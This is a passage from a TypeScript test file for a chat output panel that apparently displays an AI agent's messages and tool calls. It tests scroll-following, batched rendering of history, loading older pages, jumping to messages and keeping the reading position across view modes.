    expect(cancel).toHaveFocus();

    await fireEvent.keyDown(cancel, { key: 'Escape' });
    expect(screen.queryByRole('alert')).toBeNull();
    // The same link, as the finished reply has it.
    await vi.waitFor(() => expect(screen.getByRole('link')).toHaveFocus(), { timeout: 5000 });
  });
});

describe('OutputPanel: follows the conversation after being hidden', () => {
  // jsdom has no layout or ResizeObserver: stub both. A hidden element
  // measures 0; showing it resizes the container, which fires the observer.
  let resized: () => void;
  beforeEach(() => {
    vi.stubGlobal('ResizeObserver', class {
      constructor(cb: ResizeObserverCallback) { resized = () => cb([], this); }
      observe() {}
      unobserve() {}
      disconnect() {}
    });
    store.activeSessionId = SID;
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'hello' }] };
  });
  afterEach(() => vi.unstubAllGlobals());

  function measure(el: HTMLElement, m: { scrollTop: number; scrollHeight: number; clientHeight: number }) {
    for (const [key, value] of Object.entries(m)) {
      Object.defineProperty(el, key, { configurable: true, writable: true, value });
    }
  }
  /** The reader scrolls up from the end, to the top. */
  function scrollUp(el: HTMLElement, scrollHeight = 2000) {
    measure(el, { scrollTop: scrollHeight - 500, scrollHeight, clientHeight: 500 });
    el.dispatchEvent(new Event('scroll'));
    measure(el, { scrollTop: 0, scrollHeight, clientHeight: 500 });
    el.dispatchEvent(new Event('scroll'));
  }
  const scroller = (container: HTMLElement) => container.querySelector<HTMLElement>('.overflow-y-auto')!;

  it('jumps to the bottom when shown, over the offset the browser restores', () => {
    const { container, queryByTitle } = render(OutputPanel, { sessionId: SID });
    const el = scroller(container);
    // Output arrived while hidden; the browser brings back the old offset.
    measure(el, { scrollTop: 300, scrollHeight: 2000, clientHeight: 500 });
    resized();
    expect(el.scrollTop).toBe(2000);
    expect(queryByTitle('Scroll to bottom')).toBeNull();
  });

  it('leaves a reader who scrolled up where they are', async () => {
    const { container, findByTitle } = render(OutputPanel, { sessionId: SID });
    const el = scroller(container);
    scrollUp(el);
    await findByTitle('Scroll to bottom');
    resized();
    expect(el.scrollTop).toBe(0);
  });

  it('keeps the oldest rendered message while scrolled up and new ones arrive', async () => {
    messageStore.messagesBySession = {
      [SID]: Array.from({ length: 60 }, (_, i) => ({ kind: 'text', id: `m${i}`, text: `reply ${i}`, uuid: `a${i}` })),
    };
    messageStore.setViewMode(SID, 'detailed');
    const { container, findByTitle } = render(OutputPanel, { sessionId: SID });
    const el = scroller(container);
    await vi.waitFor(() => expect(container.querySelector('[data-msg-id="m10"]')).not.toBeNull());
    scrollUp(el, 5000);
    await findByTitle('Scroll to bottom');

    messageStore.ingestEvent(SID, { type: 'assistant_text', text: 'reply 60', uuid: 'a60' } as never);
    await tick();

    expect(container.querySelector('[data-msg-id="m10"]')).not.toBeNull();
  });

  it('renders only the latest page again after reading back, once the user sends', async () => {
    messageStore.messagesBySession = {
      [SID]: Array.from({ length: 60 }, (_, i) => ({ kind: 'text', id: `m${i}`, text: `reply ${i}`, uuid: `a${i}` })),
    };
    messageStore.setViewMode(SID, 'detailed');
    const { container, getByText } = render(OutputPanel, { sessionId: SID });
    await fireEvent.click(getByText(/older messages/));
    await tick();
    expect(container.querySelector('[data-msg-id="m0"]')).not.toBeNull();

    messageStore.ingestEvent(SID, { type: 'user_message', text: 'next', uuid: 'u-next' } as never);
    await tick();

    // The latest 50 of 61: m11 to m59 and the new prompt.
    expect(container.querySelector('[data-msg-id="m10"]')).toBeNull();
    expect(container.querySelector('[data-msg-id="m11"]')).not.toBeNull();
  });

  it('stops following the stream after a jump to an older message', async () => {
    Element.prototype.scrollIntoView = vi.fn();
    messageStore.messagesBySession = {
      [SID]: [{ kind: 'text', id: 'm1', text: 'older', uuid: 'a1' }, { kind: 'text', id: 'm2', text: 'newer', uuid: 'a2' }],
    };
    vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('m1');
    const { container } = render(OutputPanel, { sessionId: SID });
    const el = scroller(container);
    measure(el, { scrollTop: 1500, scrollHeight: 2000, clientHeight: 500 });

    messageStore.requestJump(SID, { eventIndex: 0, uuid: null, bookmarkId: '' });
    await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
    el.scrollTop = 1450; // the smooth scroll has only just started
    messageStore.streamingText = { ...messageStore.streamingText, [SID]: 'more text' };
    await tick();
    await new Promise((r) => requestAnimationFrame(() => r(null)));

    expect(el.scrollTop).toBe(1450);
    Reflect.deleteProperty(Element.prototype, 'scrollIntoView');
    vi.restoreAllMocks();
    messageStore.streamingText = {};
    messageStore.pendingJumpBySession = {};
  });

  /** A thread at its end, 2000px tall in a 500px view. */
  function atEnd() {
    const view = render(OutputPanel, { sessionId: SID });
    const el = scroller(view.container);
    measure(el, { scrollTop: 1500, scrollHeight: 2000, clientHeight: 500 });
    el.dispatchEvent(new Event('scroll'));
    const scrollTo = async (scrollTop: number, scrollHeight = el.scrollHeight) => {
      measure(el, { scrollTop, scrollHeight, clientHeight: 500 });
      el.dispatchEvent(new Event('scroll'));
      await tick();
    };
    return { ...view, el, scrollTo, following: () => view.queryByTitle('Scroll to bottom') === null };
  }

  it('goes on following when much comes at once', async () => {
    const { scrollTo, following } = atEnd();
    // The scroll to the last end, told of once the thread has grown again.
    await scrollTo(1700, 3000);
    expect(following()).toBe(true);
  });

  it('goes on following when the oldest message drawn goes as one comes', async () => {
    const { scrollTo, following } = atEnd();
    messageStore.ingestEvent(SID, { type: 'assistant_text', text: 'more', uuid: 'a9' } as never);
    await tick();
    // The browser keeps the messages in view in place: up by the one gone.
    await scrollTo(1300);
    expect(following()).toBe(true);
  });

  it('stops following on a wheel up, before it has moved', async () => {
    const { el, scrollTo, following } = atEnd();
    await fireEvent.wheel(el, { deltaY: -4 });
    expect(following()).toBe(false);
    // The last of following the output before it.
    await scrollTo(1500);
    await scrollTo(1496);
    expect(following()).toBe(false);

    await fireEvent.wheel(el, { deltaY: 4 });
    await scrollTo(1498);
    expect(following()).toBe(true);
  });

  it('follows again on a wheel down at the very end, which scrolls nothing', async () => {
    const { el, following } = atEnd();
    await fireEvent.wheel(el, { deltaY: -0.4 });
    expect(following()).toBe(false);
    await fireEvent.wheel(el, { deltaY: 4 });
    expect(following()).toBe(true);
  });

  it.each([
    ['the wheel', (el: HTMLElement) => fireEvent.wheel(el, { deltaY: 100 })],
    ['a key', (el: HTMLElement) => fireEvent.keyDown(el, { key: 'PageDown' })],
    ['Space', (el: HTMLElement) => fireEvent.keyDown(el, { key: ' ' })],
    ['touch', () => undefined],
  ])('stops following when the reader goes down through something opened at the end, with %s', async (_, press) => {
    const { el, scrollTo, following } = atEnd();
    // Opening it made the thread longer, with no scroll.
    measure(el, { scrollTop: 1500, scrollHeight: 4000, clientHeight: 500 });
    await press(el);
    await scrollTo(1600);
    await scrollTo(1700);
    expect(following()).toBe(false);
    messageStore.ingestEvent(SID, { type: 'assistant_text', text: 'more', uuid: 'a9' } as never);
    await tick();
    await tick();
    expect(el.scrollTop).toBe(1700);
    // Down at the end, it follows again.
    await scrollTo(3500);
    expect(following()).toBe(true);
  });

  it.each([
    ['a message', () => messageStore.ingestEvent(SID, { type: 'assistant_text', text: 'more', uuid: 'a9' } as never)],
    ['streamed text', () => { messageStore.streamingText = { [SID]: 'more' }; }],
  ])('goes on following on a wheel down as %s comes', async (_, comes) => {
    const { el, scrollTo, following } = atEnd();
    comes();
    measure(el, { scrollTop: 1500, scrollHeight: 3000, clientHeight: 500 });
    await fireEvent.wheel(el, { deltaY: 100 });
    await scrollTo(1500, 3000);
    expect(following()).toBe(true);
  });

  it('goes on following on a wheel up in a block that scrolls itself', async () => {
    const { el, following } = atEnd();
    const block = document.createElement('pre');
    el.append(block);
    measure(block, { scrollTop: 40, scrollHeight: 900, clientHeight: 300 });
    await fireEvent.wheel(block, { deltaY: -100 });
    expect(following()).toBe(true);
    // At its top, the thread scrolls.
    measure(block, { scrollTop: 0 } as never);
    await fireEvent.wheel(block, { deltaY: -100 });
    expect(following()).toBe(false);
  });

  it('leaves the scrollbar to a reader dragging it up as output comes', async () => {
    const { el, following } = atEnd();
    await fireEvent.mouseDown(el);
    // Dragged, and output comes before the scroll is told of.
    measure(el, { scrollTop: 1420, scrollHeight: 2300, clientHeight: 500 });
    resized();
    await tick();
    expect(el.scrollTop).toBe(1420);
    expect(following()).toBe(false);
  });

  describe('in a jump', () => {
    beforeEach(() => {
      Element.prototype.scrollIntoView = vi.fn();
      vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
      vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('u1');
    });
    afterEach(() => {
      vi.restoreAllMocks();
      Reflect.deleteProperty(Element.prototype, 'scrollIntoView');
      messageStore.pendingJumpBySession = {};
    });
    /** Jump to the message, `top` px into the thread. */
    async function jump(el: HTMLElement, top: number) {
      vi.spyOn(Element.prototype, 'getBoundingClientRect').mockImplementation(function (this: Element) {
        const y = this === el ? 0 : top - el.scrollTop;
        return { top: y, height: this === el ? 500 : 100 } as DOMRect;
      });
      messageStore.requestJump(SID, { eventIndex: 0, uuid: null, bookmarkId: '' });
      await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
      await tick();
    }

    it("doesn't follow again as its scroll leaves the end", async () => {
      const { el, scrollTo, following } = atEnd();
      await jump(el, 700);
      await scrollTo(1499);
      await scrollTo(1450);
      expect(following()).toBe(false);
      // It gets there, and the reader scrolls back near the end.
      await scrollTo(500);
      el.dispatchEvent(new Event('scrollend'));
      await scrollTo(1450);
      expect(following()).toBe(true);
    });

    it('follows again once it ends at the very end, also when it needs no scroll', async () => {
      const { el, following } = atEnd();
      await jump(el, 1900);
      expect(following()).toBe(true);
    });
  });

  it('stays at the bottom when a thread image loads after the scroll', async () => {
    messageStore.messagesBySession = {
      [SID]: [{ kind: 'user', id: 'u1', text: 'look', images: [{ name: 'shot.png', dataUrl: 'data:image/png;base64,AA' }] }],
    };
    const { container, getByRole } = render(OutputPanel, { sessionId: SID });
    const el = scroller(container);
    // Let the scroll the first render queued happen first.
    await new Promise((r) => requestAnimationFrame(r));
    measure(el, { scrollTop: 1500, scrollHeight: 2000, clientHeight: 500 });
    // The image loads and the content grows; the container's size doesn't change.
    measure(el, { scrollHeight: 2128 } as never);
    await fireEvent.load(getByRole('img', { name: 'shot.png' }));
    await vi.waitFor(() => expect(el.scrollTop).toBe(2128));
  });

  it('leaves a reader who scrolled up where they are when an image loads', async () => {
    messageStore.messagesBySession = {
      [SID]: [{ kind: 'user', id: 'u1', text: 'look', images: [{ name: 'shot.png', dataUrl: 'data:image/png;base64,AA' }] }],
    };
    const { container, getByRole, findByTitle } = render(OutputPanel, { sessionId: SID });
    const el = scroller(container);
    // Let the scroll the first render queued happen before the reader moves.
    await new Promise((r) => requestAnimationFrame(r));
    scrollUp(el);
    await findByTitle('Scroll to bottom');
    await fireEvent.load(getByRole('img', { name: 'shot.png' }));
    await new Promise((r) => requestAnimationFrame(r));
    expect(el.scrollTop).toBe(0);
  });

  it('ignores scroll events while hidden', async () => {
    const { container, findByTitle, getByTitle } = render(OutputPanel, { sessionId: SID });
    const el = scroller(container);
    scrollUp(el);
    await findByTitle('Scroll to bottom');
    measure(el, { scrollTop: 0, scrollHeight: 0, clientHeight: 0 });
    el.dispatchEvent(new Event('scroll'));
    await tick();
    expect(getByTitle('Scroll to bottom')).toBeInTheDocument();
  });
});

describe('OutputPanel: drawing a loaded page', () => {
  const replies = (n: number) => Array.from({ length: n }, (_, i) => ({ kind: 'text', id: `m${i}`, text: `reply ${i}`, uuid: `a${i}` }));
  const drawn = (container: HTMLElement) => [...container.querySelectorAll<HTMLElement>('[data-msg-id]')].map((el) => el.dataset.msgId);

  beforeEach(() => {
    store.activeSessionId = SID;
    messageStore.setViewMode(SID, 'detailed');
  });
  afterEach(() => vi.restoreAllMocks());

  it('draws history that loads into an empty thread newest first, then the rest a batch per frame', async () => {
    const { container } = render(OutputPanel, { sessionId: SID });
    // Count what each DOM update adds, to see the first one stays small.
    const added: number[] = [];
    new MutationObserver((records) => {
      added.push(records.reduce((n, r) => n + [...r.addedNodes].filter((node) => node instanceof HTMLElement && node.dataset.msgId).length, 0));
    }).observe(container, { childList: true, subtree: true });

    messageStore.messagesBySession = { [SID]: replies(60) as never };
    await tick();

    expect(drawn(container)).toEqual(Array.from({ length: 10 }, (_, i) => `m${50 + i}`));
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(50));
    expect(drawn(container)[0]).toBe('m10');
    expect(Math.max(...added)).toBe(10);
  });

  it('draws a page already there when the pane mounts the same way', async () => {
    messageStore.messagesBySession = { [SID]: replies(30) as never };
    const { container } = render(OutputPanel, { sessionId: SID });

    expect(drawn(container)).toHaveLength(10);
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(30));
  });

  it('keeps a reader who scrolled up in place as older batches join above', async () => {
    messageStore.messagesBySession = { [SID]: replies(30) as never };
    const { container } = render(OutputPanel, { sessionId: SID });
    const el = layOut(container);
    el.scrollTop = 200;
    el.dispatchEvent(new Event('scroll'));

    await vi.waitFor(() => expect(drawn(container)).toHaveLength(30));
    await tick();
    // Two batches of ten joined above, 1000px each.
    expect(el.scrollTop).toBe(2200);
  });

  it('makes up only what the browser did not when older batches join above', async () => {
    messageStore.messagesBySession = { [SID]: replies(20) as never };
    const { container } = render(OutputPanel, { sessionId: SID });
    const el = layOut(container);
    el.scrollTop = 200;
    el.dispatchEvent(new Event('scroll'));
    // Scroll anchoring, as Chromium does above the top: rows drawn above the
    // one in view move the scroll offset with them as they're laid out.
    let rowsSeen = drawn(container).length;
    new MutationObserver(() => {
      const now = drawn(container).length;
      el.scrollTop += (now - rowsSeen) * 100;
      rowsSeen = now;
    }).observe(el, { childList: true });

    await vi.waitFor(() => expect(drawn(container)).toHaveLength(20));
    await tick();
    // One batch of ten, 1000px, moved by the browser alone.
    expect(el.scrollTop).toBe(1200);
  });

  it('draws a short thread at once', () => {
    messageStore.messagesBySession = { [SID]: replies(8) as never };
    const { container } = render(OutputPanel, { sessionId: SID });

    expect(drawn(container)).toHaveLength(8);
  });

  it('draws older messages the user asks for at once', async () => {
    messageStore.messagesBySession = { [SID]: replies(60) as never };
    const { container, getByText } = render(OutputPanel, { sessionId: SID });
    expect(drawn(container)).toHaveLength(10);

    await fireEvent.click(getByText(/older messages/));
    await tick();

    expect(drawn(container)).toHaveLength(60);
  });

  it('adds new messages to a thread that has loaded without batching them', async () => {
    messageStore.messagesBySession = { [SID]: replies(12) as never };
    const { container } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(12));

    messageStore.ingestEvent(SID, { type: 'assistant_text', text: 'reply 12', uuid: 'a12' } as never);
    await tick();

    expect(drawn(container)).toHaveLength(13);
  });
});

describe('OutputPanel: scrolling up loads older messages', () => {
  const texts = (prefix: string, n: number): ChatMessage[] =>
    Array.from({ length: n }, (_, i) => ({ kind: 'text', id: `${prefix}${i}`, text: `${prefix} ${i}`, uuid: `${prefix}-${i}` }));
  const tools = (prefix: string, n: number): ChatMessage[] =>
    Array.from({ length: n }, (_, i) => ({ kind: 'tool_call', id: `${prefix}${i}`, toolName: 'Read', toolInput: { file_path: 'a.ts' }, toolUseId: `${prefix}-tu${i}`, uuid: `${prefix}-${i}`, pending: false }));
  const drawn =(container: HTMLElement) => [...container.querySelectorAll<HTMLElement>('[data-msg-id]')].map((el) => el.dataset.msgId);
  const scrollTo = (el: HTMLElement, top: number) => {
    el.scrollTop = top;
    el.dispatchEvent(new Event('scroll'));
  };
  const nextFrame = () => new Promise((r) => requestAnimationFrame(r));

  beforeEach(() => {
    store.activeSessionId = SID;
    messageStore.setViewMode(SID, 'detailed');
  });
  afterEach(() => {
    vi.restoreAllMocks();
    Reflect.deleteProperty(Element.prototype, 'scrollIntoView');
    messageStore.pendingJumpBySession = {};
  });

  it('draws the next older messages near the top, keeping the one in view where it is', async () => {
    messageStore.messagesBySession = { [SID]: texts('m', 80) };
    const { container } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(50));
    const el = layOut(container);

    // At the very top, reading m30, the oldest drawn.
    scrollTo(el, 0);

    await vi.waitFor(() => expect(drawn(container)).toHaveLength(80));
    await tick();
    expect(drawn(container)[0]).toBe('m0');
    // Thirty rows of 100px joined above m30.
    expect(el.scrollTop).toBe(3000);
  });

  it('draws them a batch per frame', async () => {
    messageStore.messagesBySession = { [SID]: texts('m', 80) };
    const { container } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(50));
    const el = layOut(container);
    const added: number[] = [];
    new MutationObserver((records) => {
      added.push(records.reduce((n, r) => n + [...r.addedNodes].filter((node) => node instanceof HTMLElement && node.dataset.msgId).length, 0));
    }).observe(el, { childList: true });

    scrollTo(el, 0);

    await vi.waitFor(() => expect(drawn(container)).toHaveLength(80));
    expect(Math.max(...added)).toBe(10);
  });

  it('leaves them until the reader is within a screen of the top', async () => {
    messageStore.messagesBySession = { [SID]: texts('m', 80) };
    const { container, findByTitle } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(50));
    const el = layOut(container);

    scrollTo(el, 600);
    await findByTitle('Scroll to bottom');
    await nextFrame();
    await tick();

    expect(drawn(container)).toHaveLength(50);
  });

  it('reads the next page of history once the loaded messages are all drawn', async () => {
    messageStore.messagesBySession = { [SID]: texts('r', 20) };
    messageStore.setPagination(SID, 300, 100);
    const load = vi.spyOn(messageStore, 'loadOlderEvents').mockImplementation(async () => {
      messageStore.messagesBySession = { [SID]: [...texts('o', 60), ...messageStore.getMessages(SID)] };
      messageStore.setPagination(SID, 300, 0);
    });
    const { container, findByText } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(20));
    const el = layOut(container);

    scrollTo(el, 0);

    // Fifty more of the sixty it read, above r0, which stays in place.
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(70));
    await tick();
    expect(load).toHaveBeenCalledTimes(1);
    expect(drawn(container)[0]).toBe('o10');
    expect(el.scrollTop).toBe(5000);
    await findByText(/Load 10 older messages/);
  });

  it('reads on past a page of history that holds nothing the view shows', async () => {
    messageStore.setViewMode(SID, 'focus');
    messageStore.messagesBySession = { [SID]: texts('r', 20) };
    messageStore.setPagination(SID, 600, 400);
    // Tool calls only (Focus hides them), then replies.
    const pages = [tools('t', 10), [...texts('o', 60), { kind: 'user', id: 'u0', text: 'next' } as ChatMessage]];
    const load = vi.spyOn(messageStore, 'loadOlderEvents').mockImplementation(async () => {
      messageStore.messagesBySession = { [SID]: [...pages.shift()!, ...messageStore.getMessages(SID)] };
      messageStore.setPagination(SID, 600, pages.length * 200);
    });
    const { container } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(20));
    const el = layOut(container);

    scrollTo(el, 0);

    await vi.waitFor(() => expect(drawn(container)).toHaveLength(70));
    expect(load).toHaveBeenCalledTimes(2);
  });

  it('keeps a fold of notes at the top in place as older notes join it', async () => {
    messageStore.setViewMode(SID, 'focus');
    // One run of notes between tool calls (hidden in Focus), so one fold.
    const run = Array.from({ length: 70 }, (_, i) => [texts('n', 70)[i], tools('t', 70)[i]]).flat();
    messageStore.messagesBySession = { [SID]: [{ kind: 'user', id: 'u1', text: 'fix it' }, ...run, { kind: 'text', id: 'ans', text: 'Done', uuid: 'a-ans' }] };
    const { container } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(50));
    const el = layOut(container, 400);

    // Reading the fold, drawn anew as each batch of older notes joins it.
    scrollTo(el, 0);

    await vi.waitFor(() => expect(drawn(container)).toContain('u1'));
    await tick();
    // The prompt, one 400px row, joined above it.
    expect(el.scrollTop).toBe(400);
  });

  it('draws nothing above a jump that began while a page of history loaded', async () => {
    Element.prototype.scrollIntoView = vi.fn();
    messageStore.messagesBySession = { [SID]: texts('r', 20) };
    messageStore.setPagination(SID, 300, 100);
    let finishLoad!: () => void;
    const load = vi.spyOn(messageStore, 'loadOlderEvents').mockImplementation(() => new Promise<void>((resolve) => {
      finishLoad = () => {
        messageStore.messagesBySession = { [SID]: [...texts('o', 60), ...messageStore.getMessages(SID)] };
        messageStore.setPagination(SID, 300, 0);
        resolve();
      };
    }));
    vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('r5');
    const { container } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(20));
    const el = layOut(container);
    scrollTo(el, 0);
    await vi.waitFor(() => expect(load).toHaveBeenCalled());

    messageStore.requestJump(SID, { eventIndex: 105, uuid: null, bookmarkId: '' });
    await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
    finishLoad();
    await tick();
    await nextFrame();
    await nextFrame();
    await tick();

    expect(drawn(container)).toHaveLength(20);
  });

  it("doesn't follow the bottom when an older page joins above a prompt", async () => {
    messageStore.messagesBySession = { [SID]: [...texts('r', 20), { kind: 'user', id: 'u1', text: 'go on' }] };
    const { container, getByTitle, findByTitle } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(21));
    const el = layOut(container);
    scrollTo(el, 600);
    await findByTitle('Scroll to bottom');

    // As the "Load older events" button or a jump loads a page.
    messageStore.messagesBySession = { [SID]: [...texts('o', 60), ...messageStore.getMessages(SID)] };
    await tick();

    expect(getByTitle('Scroll to bottom')).toBeInTheDocument();
    expect(drawn(container)[0]).toBe('r0');
  });

  it("waits for the reader's own scroll after a jump", async () => {
    Element.prototype.scrollIntoView = vi.fn();
    messageStore.messagesBySession = { [SID]: texts('m', 80) };
    vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('m30');
    const { container } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(50));
    const el = layOut(container);

    messageStore.requestJump(SID, { eventIndex: 30, uuid: null, bookmarkId: '' });
    await vi.waitFor(() => expect(Element.prototype.scrollIntoView).toHaveBeenCalled());
    // The jump's smooth scroll passes near the top.
    scrollTo(el, 100);
    await nextFrame();
    await tick();
    expect(drawn(container)).toHaveLength(50);

    await fireEvent.wheel(el);
    scrollTo(el, 50);
    await vi.waitFor(() => expect(drawn(container)).toHaveLength(80));
  });
});

describe('OutputPanel: another view', () => {
  /** Thirty turns: a prompt, four steps and an answer each. */
  const turns = (): ChatMessage[] => Array.from({ length: 30 }, (_, t) => [
    { kind: 'user', id: `u${t}`, text: `prompt ${t}` },
    ...Array.from({ length: 4 }, (_, i) => ({ kind: 'tool_call', id: `t${t}-${i}`, toolName: 'Read', toolInput: { file_path: 'a.ts' }, toolUseId: `tu${t}-${i}`, uuid: '', pending: false, result: 'x' })),
    { kind: 'text', id: `a${t}`, text: `answer ${t}`, uuid: `ua${t}` },
  ] as ChatMessage[]).flat();
  const topOf = (el: HTMLElement, id: string) => el.querySelector(`[data-msg-id="${id}"]`)!.getBoundingClientRect().top;

  async function readingAt(id: string, mode: 'detailed' | 'summary' | 'focus', messages = turns()) {
    store.activeSessionId = SID;
    messageStore.setViewMode(SID, mode);
    messageStore.messagesBySession = { [SID]: messages };
    const { container } = render(OutputPanel, { sessionId: SID });
    await vi.waitFor(() => expect(container.querySelector('[data-msg-id="a25"]')).not.toBeNull());
    // The older ones too.
    const more = screen.queryAllByRole('button', { name: /^(Show all|↑ Load)/ }).at(-1);
    if (more) await fireEvent.click(more);
    await vi.waitFor(() => expect(container.querySelector('[data-msg-id="u0"]')).not.toBeNull());
    const el = layOut(container, 200);
    el.scrollTop += topOf(el, id) + 20;
    el.dispatchEvent(new Event('scroll'));
    await tick();
    expect(topOf(el, id)).toBe(-20);
    return el;
  }
  const show = async (mode: 'detailed' | 'summary' | 'focus') => {
    messageStore.setViewMode(SID, mode);
    await tick();
    await tick();
  };
  afterEach(() => vi.restoreAllMocks());

  it('keeps the message at the top of the view where it was', async () => {
    const el = await readingAt('a12', 'detailed');
    for (const mode of ['summary', 'focus', 'detailed'] as const) {
      await show(mode);
      expect(topOf(el, 'a12')).toBe(-20);
    }
  });

  it('is not put off by the messages in the closed folds above it', async () => {
    const el = await readingAt('a12', 'focus', turns().map((m) => (/-[02]$/.test(m.id) ? { kind: 'text', id: m.id, text: 'note', uuid: `u${m.id}` } : m)));
    expect(el.querySelector('details[data-notes]')).not.toBeNull();
    await show('detailed');
    expect(topOf(el, 'a12')).toBe(-20);
  });

  it('goes to the last message before one it leaves out', async () => {
    const el = await readingAt('t12-2', 'detailed');
    await show('summary');
    // The step is folded into its turn.
    expect(topOf(el, 'u12')).toBe(0);
  });

  it('stays at the end when it was there', async () => {
    const el = await readingAt('a12', 'summary');
    await fireEvent.click(screen.getByTitle('Scroll to bottom'));
    await tick();
    await show('detailed');
    expect(el.scrollTop).toBeGreaterThanOrEqual(el.scrollHeight - 500);
  });

  /** Scrolls `el` as a browser does: never past its end, with a scroll event
   *  for each change, whoever made it. Returns how to let frames go by. */
  function scrollsLikeABrowser(el: HTMLElement) {
    let at = el.scrollTop;
    Object.defineProperty(el, 'scrollTop', {
      configurable: true,
      get: () => (at = Math.max(0, Math.min(at, el.scrollHeight - el.clientHeight))),
      set: (top: number) => { at = Math.max(0, Math.min(top, el.scrollHeight - el.clientHeight)); },
    });
    let told = el.scrollTop;
    return async (frames: number) => {
      for (let i = 0; i < frames; i++) {
        await new Promise((r) => requestAnimationFrame(r));
        if (el.scrollTop !== told) {
          told = el.scrollTop;
          el.dispatchEvent(new Event('scroll'));
        }
        await tick();
      }
    };
  }
  const following = () => screen.queryByTitle('Scroll to bottom') === null;

  it('stays in place when Focus folds the messages around it into a few lines, and follows from the end again', async () => {
    const notes = (t: number) => Array.from({ length: 60 }, (_, i) => [
      { kind: 'text', id: `n${t}-${i}`, text: 'note', uuid: `un${t}-${i}` },
      { kind: 'tool_call', id: `t${t}-${i}`, toolName: 'Read', toolInput: { file_path: 'a.ts' }, toolUseId: `tu${t}-${i}`, uuid: '', pending: false, result: 'x' },
    ]).flat();
    store.activeSessionId = SID;
    messageStore.setViewMode(SID, 'detailed');
    messageStore.messagesBySession = { [SID]: Array.from({ length: 10 }, (_, t) => [
      { kind: 'user', id: `u${t}`, text: `prompt ${t}`, uuid: `uu${t}` }, ...notes(t), { kind: 'text', id: `a${t}`, text: `answer ${t}`, uuid: `ua${t}` },
    ] as ChatMessage[]).flat() };
    vi.spyOn(messageStore, 'loadOlderUntil').mockResolvedValue();
    vi.spyOn(messageStore, 'findMessageForEvent').mockResolvedValue('a2');
    Element.prototype.scrollIntoView = () => {};
    const { container } = render(OutputPanel, { sessionId: SID });
    messageStore.requestJump(SID, { eventIndex: 1, uuid: null, bookmarkId: '' });
    await vi.waitFor(() => expect(container.querySelector('[data-msg-id="a2"]')).not.toBeNull());
    const el = layOut(container);
    // Taller than what is drawn in Focus at first.
    Object.defineProperty(el, 'clientHeight', { configurable: true, value: 900 });
    const frames = scrollsLikeABrowser(el);
    await frames(20);
    await fireEvent.wheel(el, { deltaY: -1 });
    el.scrollTop += topOf(el, 'a2');
    await frames(10);
    expect(topOf(el, 'a2')).toBe(0);
    expect(following()).toBe(false);

    messageStore.setViewMode(SID, 'focus');
    await frames(20);
    expect(topOf(el, 'a2')).toBe(0);
    expect(following()).toBe(false);

    await fireEvent.wheel(el, { deltaY: 1 });
    el.scrollTop = el.scrollHeight;
    await frames(1);
    expect(following()).toBe(true);
  });

  it("doesn't follow because the thread got shorter, until the reader goes on down from its end", async () => {
    const el = await readingAt('a27', 'detailed');
    const frames = scrollsLikeABrowser(el);
    messageStore.messagesBySession[SID] = messageStore.getMessages(SID).slice(0, 27 * 6);
    await frames(2);
    expect(el.scrollTop).toBe(el.scrollHeight - 500);
    expect(following()).toBe(false);
    await fireEvent.keyDown(el, { key: 'PageDown' });
    expect(following()).toBe(true);
  });
});

describe('OutputPanel: a thread too short to scroll reads on', () => {
  /** Drawn a batch per frame: about half a second here, more on a busy machine. */
  const DRAWN = { timeout: 5000 };
  const texts = (prefix: string, n: number): ChatMessage[] =>
    Array.from({ length: n }, (_, i) => ({ kind: 'text', id: `${prefix}${i}`, text: `${prefix} ${i}`, uuid: `${prefix}-${i}` }));
  const tools = (prefix: string, n: number): ChatMessage[] =>
    Array.from({ length: n }, (_, i) => ({ kind: 'tool_call', id: `${prefix}${i}`, toolName: 'Read', toolInput: { file_path: 'a.ts' }, toolUseId: `${prefix}-tu${i}`, uuid: `${prefix}-${i}`, pending: false }));
  const drawn = (container: HTMLElement) => [...container.querySelectorAll<HTMLElement>('[data-msg-id]')].map((el) => el.dataset.msgId);
  const nextFrame = () => new Promise((r) => requestAnimationFrame(r));

  /** loadOlderEvents, prepending `pages` (newest first) one per call, with
   *  `left[i]` events still unloaded after page i. */
  function pagesOfHistory(pages: ChatMessage[][], left: number[]) {
    return vi.spyOn(messageStore, 'loadOlderEvents').mockImplementation(async () => {
      messageStore.messagesBySession = { [SID]: [...pages.shift()!, ...messageStore.getMessages(SID)] };
      messageStore.setPagination(SID, 600, left.shift()!);
    });
  }

  beforeEach(() => {
    store.activeSessionId = SID;
    messageStore.setViewMode(SID, 'detailed');
  });
  afterEach(() => vi.restoreAllMocks());

  it('reads older history until a Focus thread whose newest page shows nothing fills the view', async () => {
    messageStore.setViewMode(SID, 'focus');
    // The newest page: tool calls only, which Focus hides.
    messageStore.messagesBySession = { [SID]: tools('t', 30) };
    messageStore.setPagination(SID, 600, 400);
